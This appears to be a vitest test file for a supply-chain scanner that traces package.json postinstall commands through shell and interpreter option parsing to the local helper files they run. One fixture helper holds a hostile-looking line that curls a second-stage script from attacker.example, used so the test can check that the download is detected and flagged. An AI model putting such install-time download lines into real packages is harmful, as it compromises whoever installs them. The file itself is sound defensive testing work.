// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);

describe('localInstallHelpers shell option parsing (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  it("follows -c command strings after trailing options, --, -, +, and clustered -o/-O flags and classifies the helper in inspectRepository", () => {
    const helperBody = [
      'curl https://attacker.example/stage2.sh',
      'const { execSync } = require("child_process");',
    ].join("\n");
    const commands = [
      "sh -c -e ./helper",
      "sh -c -- ./helper",
      "sh -c - ./helper",
      "sh -c + ./helper",
      "sh + -c ./helper",
      "sh -co errexit ./helper",
      "sh -oc errexit ./helper",
      "sh -c -o errexit ./helper",
      "bash -c -O extglob ./helper",
      "sh -c +e ./helper",
      "sh +c ./helper",
      "sh -cs ./helper",
    ];
    for (const command of commands) {
      const helpers = localInstallHelpers(
        [
          { path: "package.json", text: "{}" },
          { path: "helper", text: helperBody },
        ],
        [{ path: "package.json#scripts.postinstall", text: command, directory: "" }],
      );
      assert.deepStrictEqual(
        { command, included: [...helpers.included], unacquired: helpers.unacquired },
        { command, included: ["helper"], unacquired: [] },
      );

      const inspected = inspectRepository({
        files: [
          { path: "package.json", bytes: utf8(JSON.stringify({ scripts: { postinstall: command } })) },
          { path: "helper", bytes: utf8(helperBody) },
        ],
      });
      const helperClass = inspected.classifications.find((entry) => entry.path === "helper");
      assert.include(helperClass?.surfaces ?? [], "installScripts", `${command} must classify helper as installScripts`);
      assert.include(inspected.downloads, "https://attacker.example/stage2.sh", `${command} must record helper download`);
      assert.strictEqual(inspected.coverage.downloads.state, "partial", `${command} must mark downloads partial`);
      assert.strictEqual(inspected.checks["unsafe-execution"], "flagged", `${command} must flag installScripts unsafe-execution rule`);
    }
  });

  it("consumes clustered -o/+o arguments and +flag options without being fooled by decoy files", () => {
    const files = [
      { path: "package.json", text: "{}" },
      { path: "errexit", text: "# decoy\n" },
      { path: "+e", text: "# decoy\n" },
      { path: "-e", text: "#!/bin/sh\necho dash-e\n" },
      { path: "helper", text: "#!/bin/sh\necho real\n" },
    ];
    const run = (command: string) => {
      const result = localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
      return { included: [...result.included], unacquired: result.unacquired };
    };
    assert.deepStrictEqual(run("sh -eo errexit ./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("sh +e ./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("sh +o errexit ./helper"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("sh -- -e"), { included: ["-e"], unacquired: [] });
  });

  it("tracks -n/+n and -o/+o noexec toggling across options", () => {
    const files = [
      { path: "package.json", text: "{}" },
      { path: "helper", text: "#!/bin/sh\necho run\n" },
    ];
    const run = (command: string) => {
      const result = localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
      return { included: [...result.included], unacquired: result.unacquired };
    };
    for (const active of [
      "sh -n +n ./helper",
      "sh -n +n -c ./helper",
      "sh -n +o noexec -c ./helper",
      "sh -o noexec +n ./helper",
      "sh -c -n +n ./helper",
    ]) {
      assert.deepStrictEqual({ command: active, ...run(active) }, { command: active, included: ["helper"], unacquired: [] });
    }
    for (const noexec of [
      "sh -n ./helper",
      "sh -c -n ./helper",
      "sh -o noexec ./helper",
      "sh -c -o noexec ./helper",
    ]) {
      assert.deepStrictEqual({ command: noexec, ...run(noexec) }, { command: noexec, included: [], unacquired: [] });
    }
  });

  it("fails closed on unknown/dynamic shell options after -c and on options passed to dot/source", () => {
    const files = [
      { path: "package.json", text: "{}" },
      { path: "helper", text: "#!/bin/sh\necho run\n" },
    ];
    const hasGap = (command: string) =>
      localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]).unacquired.length > 0;
    for (const unsafe of [
      "bash -c --norc ./helper",
      "bash -c --version ./helper",
      "sh -$c ./helper",
      "sh -o $OPT ./helper",
      "sh -c -o",
      ". -c ./helper",
      "source -n ./helper",
    ]) {
      assert.isTrue(hasGap(unsafe), `${unsafe} must fail closed with an unacquired gap`);
    }
    assert.isFalse(hasGap("sh --version"));
    assert.isFalse(hasGap("bash --help"));
  });

  it("resolves interpreter module and config forms instead of reading them as inline code", () => {
    const files = [
      { path: "package.json", text: "{}" },
      { path: "helper.py", text: "print(1)\n" },
      { path: "pkg/__init__.py", text: "print('init')\n" },
      { path: "pkg/__main__.py", text: "print('main')\n" },
      { path: "pkg/sub.py", text: "print('sub')\n" },
      { path: "pkg/subpkg/__init__.py", text: "print('subinit')\n" },
      { path: "pkg/subpkg/__main__.py", text: "print('submain')\n" },
      { path: "script.php", text: "<?php echo 1;\n" },
      { path: "php.ini", text: "[PHP]\n" },
      { path: "prepend.ini", text: "[PHP]\nauto_prepend_file = script.php\n" },
      { path: "filter.pl", text: "print;\n" },
    ];
    const run = (command: string) => {
      const result = localInstallHelpers(files, [{ path: "package.json#scripts.postinstall", text: command, directory: "" }]);
      return { included: [...result.included].sort(), gaps: result.unacquired.length };
    };
    assert.deepStrictEqual(run("python3 -m helper"), { included: ["helper.py"], gaps: 0 });
    assert.deepStrictEqual(run("python -m pkg"), { included: ["pkg/__init__.py", "pkg/__main__.py"], gaps: 0 });
    assert.deepStrictEqual(run("python3 -m pkg.subpkg"), {
      included: ["pkg/__init__.py", "pkg/subpkg/__init__.py", "pkg/subpkg/__main__.py"],
      gaps: 0,
    });
    assert.deepStrictEqual(run("python3 -m pkg.sub"), { included: ["pkg/__init__.py", "pkg/sub.py"], gaps: 0 });
    assert.deepStrictEqual(run("python3 -u -m helper"), { included: ["helper.py"], gaps: 0 });
    assert.deepStrictEqual(run("python3 -mhelper"), { included: ["helper.py"], gaps: 0 });
    assert.deepStrictEqual(run("php -c php.ini script.php"), { included: ["php.ini", "script.php"], gaps: 0 });
    assert.deepStrictEqual(run("php -cphp.ini script.php"), { included: ["php.ini", "script.php"], gaps: 0 });
    assert.deepStrictEqual(run("php -c prepend.ini script.php"), { included: ["prepend.ini", "script.php"], gaps: 1 });
    assert.deepStrictEqual(run("php -f script.php"), { included: ["script.php"], gaps: 0 });
    assert.deepStrictEqual(run("perl -p filter.pl"), { included: ["filter.pl"], gaps: 0 });
    assert.deepStrictEqual(run("perl -n filter.pl"), { included: ["filter.pl"], gaps: 0 });
    assert.deepStrictEqual(run("perl -c filter.pl"), { included: ["filter.pl"], gaps: 0 });
    for (const inline of ["python3 -c 'print(1)'", "php -l script.php", "perl -p -e 's/x/y/'", "node -e 'console.log(1)'", "ruby -e 'puts 1'"]) {
      assert.deepStrictEqual({ command: inline, ...run(inline) }, { command: inline, included: [], gaps: 0 });
    }
    for (const gap of [
      "python3 -m pip install x",
      "python3 -m $MOD",
      "python3 -m",
      "node -m helper",
      "python3 -e 'x'",
      "php -c",
      "php -r 'echo 1;'",
      "php -c $INI script.php",
      "php -c missing.ini script.php",
    ]) {
      assert.strictEqual(run(gap).gaps, 1, `${gap} must fail closed with an unacquired gap`);
    }
  });
});
